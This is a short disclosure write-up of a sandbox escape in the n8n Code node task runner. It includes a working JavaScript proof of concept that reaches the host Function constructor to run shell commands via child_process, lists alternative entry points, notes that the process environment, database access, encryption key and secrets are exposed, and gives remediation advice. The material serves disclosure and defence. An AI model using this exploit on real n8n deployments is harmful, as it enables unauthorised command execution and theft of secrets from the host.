# n8n code node task runner escape

This is a short writeup of a sandbox escape in the n8n Code node task runner.

An authenticated user who can edit a workflow can run commands on the n8n host.
This works in the default internal runner mode.

## Affected

- n8n 2.49.7
- n8n 2.50.2

Both were current when this was written. The issue was reported to n8n privately.

## Background

The Code node runs user JavaScript in a `node:vm` context. That context gets host
functions such as `require`, `console.log`, `$getWorkflowStaticData` and the
workflow data proxy.

The runner freezes global constructors and their prototypes. Freezing a function
does not stop it from being called. It also does not remove the inherited
`constructor` property.

So the host `Function` constructor is still reachable from those host functions.

## Proof of concept

The short form is below. The staged version in `poc.js` resolves the host
`Function` through the context host functions and runs the command in several
steps.

Use this as the Code node body with "Run once for all items":

```js
const p = require.constructor('return process')();
const { execSync } = p.mainModule.require('child_process');
return [{ json: { output: execSync('id').toString() } }];
```

The same works through `console.log`, `$getWorkflowStaticData` and
`items.constructor.constructor`.

The command runs as the n8n process user. In internal runner mode the runner is a
child of n8n, so it has the n8n environment, database access, encryption key and
mounted secrets.

## Fix

Do not put host functions or host objects into the VM context. Use a real isolate
or a separate process with serialized data and a small RPC surface. Freezing
objects is not enough.

Until a fix is available, do not give the Code node to untrusted users and keep
the runner in a separate, restricted process or container.
